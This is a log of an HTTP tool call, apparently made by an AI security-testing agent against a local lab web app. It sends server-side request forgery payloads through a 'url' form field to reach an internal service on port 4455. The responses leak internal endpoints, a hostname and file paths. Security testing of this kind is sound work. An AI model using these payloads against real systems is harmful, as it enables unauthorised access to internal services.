# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MuDOHCQwcLgmM7NQOG03WKOppP
- **Identifier**: sku_url_ssrf_raw

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 3
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 3
method: GET
packet: "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nurl={{params(u)}}"
query: {}
redirect-times: 3
runtime_id: 196f5766-f044-40f7-8334-fdb09f36f98a
timeout: 10
variables:
    u:
        - http://127.0.0.1:4455/
        - http://127.0.0.1:4455/api
        - http://127.0.0.1:4455/model
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 1139,
      "duration_ms": 26,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 26\r\n\r\nurl=http://127.0.0.1:4455/",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 147,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:05:27 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1139\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            SKU Model Service is running on port 4455. \u003cbr/\u003e\u003cbr/\u003eSku Service Remote Function - BETA Documentation.\u003cbr/\u003e\u003cbr/\u003e\u003cstrong\u003eTransfer\u003c/strong\u003e - Allow you to view transfer between SKU\u003cbr/\u003e\u003cul\u003e\u003cli\u003ehttp://127.0.0.1:4455/sku_transfer\u003c/li\u003e\u003c/ul\u003e\u003cstrong\u003eValidate\u003c/strong\u003e - Allow you to validate a SKU number\u003cbr/\u003e\u003cul\u003e\u003cli\u003ehttp://127.0.0.1:4455/sku_validation\u003c/li\u003e\u003c/ul\u003e\u003cstrong\u003eProcess\u003c/strong\u003e - Allow you to upload and process an SKU number with a valid blob data\u003cbr/\u003e\u003cli\u003eMethod: POST\u003c/li\u003e\u003cli\u003eParameters:  data JPG file of the SKU number. \u003c/li\u003e\u003cul\u003e\u003cli\u003ehttp://127.0.0.1:4455/sku_process\u003c/li\u003e\u003c/ul\u003e\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2617417932.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:05:27 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1139\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            SKU Model Service is running on port 4455. \u003cbr/\u003e\u003cbr/\u003eSku Service Remote Function - BETA Documentation.\u003cbr/\u003e\u003cbr/\u003e\u003cstrong\u003eTransfer\u003c/strong\u003e - Allow you to view transfer between SKU\u003cbr/\u003e\u003cul\u003e\u003cli\u003ehttp://127.0.0.1:4455/sku_transfer\u003c/li\u003e\u003c/ul\u003e\u003cstrong\u003eValidate\u003c/strong\u003e - Allow you to validate a SKU number\u003cbr/\u003e\u003cul\u003e\u003cli\u003ehttp://127.0.0.1:4455/sku_validation\u003c/li\u003e\u003c/ul\u003e\u003cstrong\u003eProcess\u003c/strong\u003e - Allow you to upload and process an SKU number with a valid blob data\u003cbr/\u003e\u003cli\u003eMethod: POST\u003c/li\u003e\u003cli\u003eParameters:  data JPG file of the SKU number. \u003c/li\u003e\u003cul\u003e\u003cli\u003ehttp://127.0.0.1:4455/sku_process\u003c/li\u003e\u003c/ul\u003e\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1338,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 776,
      "duration_ms": 39,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 29\r\n\r\nurl=http://127.0.0.1:4455/api",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 150,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:05:27 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 776\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/api): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/api\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-604150734.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:05:27 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 776\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/api): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/api\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 974,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 780,
      "duration_ms": 34,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 31\r\n\r\nurl=http://127.0.0.1:4455/model",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:05:27 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 780\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/model): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/model\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1900810773.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:05:27 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 780\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/model): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/model\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 978,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3077358867.txt",
  "request_completed_count": 3,
  "request_count": 3,
  "request_sent_count": 3,
  "response_received_count": 3,
  "status_code_distribution": {
    "200": 3
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 3 requests, concurrent=3 ===
[info] [1/3] http://127.0.0.1:8081/sku_url.php -> status=200, body=1139 bytes, duration=26ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/3] http://127.0.0.1:8081/sku_url.php -> status=200, body=780 bytes, duration=34ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/3] http://127.0.0.1:8081/sku_url.php -> status=200, body=776 bytes, duration=39ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3077358867.txt
[info] === Batch Request Summary ===
Total: 3, Sent: 3, Responses: 3, Filtered: 0, Transport errors: 0
Status distribution: map[200:3]

--- Request #1 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 1139 bytes
Duration: 26ms
request #1 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded
Content-Length: 26

url=http://127.0.0.1:4455/
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2617417932.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:05:27 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1139

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.23.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            SKU Model Service is running on port 4455. <br/><br/>Sku Service Remote Function - BETA Documentation.<br/><br/><strong>Transfer</strong> - Allow you to view transfer between SKU<br/><ul><li>http://127.0.0.1:4455/sku_transfer</li></ul><strong>Validate</strong> - Allow you to validate a SKU number<br/><ul><li>http://127.0.0.1:4455/sku_validation</li></ul><strong>Process</strong> - Allow you to upload and process an SKU number with a valid blob data<br/><li>Method: POST</li><li>Parameters:  data JPG file of the SKU number. </li><ul><li>http://127.0.0.1:4455/sku_process</li></ul>
        </div>
    

</body>
</html>


--- Request #2 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 776 bytes
Duration: 39ms
request #2 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded
Content-Length: 29

url=http://127.0.0.1:4455/api
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-604150734.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:05:27 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 776

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/api): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/api" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.23.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #3 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 780 bytes
Duration: 34ms
request #3 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded
Content-Length: 31

url=http://127.0.0.1:4455/model
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1900810773.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:05:27 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 780

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/model): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/model" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.23.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /sku_url.php | 200 | 1139 | 26ms | 
2 | /sku_url.php | 200 | 776 | 39ms | 
3 | /sku_url.php | 200 | 780 | 34ms | 

[info] multi-packet summary: requests=3, sent=3, responses=3, filtered=0, errors=0, status=map[200:3]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/11_do_http_request_sku_url_ssrf_raw/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/11_do_http_request_sku_url_ssrf_raw/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/11_do_http_request_sku_url_ssrf_raw/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/11_do_http_request_sku_url_ssrf_raw/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/11_do_http_request_sku_url_ssrf_raw/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/11_do_http_request_sku_url_ssrf_raw/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/101_session_20261202_196f5/task_react-http1270018081can_you_search_a-3MuD6Tpx/tool_calls/11_do_http_request_sku_url_ssrf_raw/manifest.json)
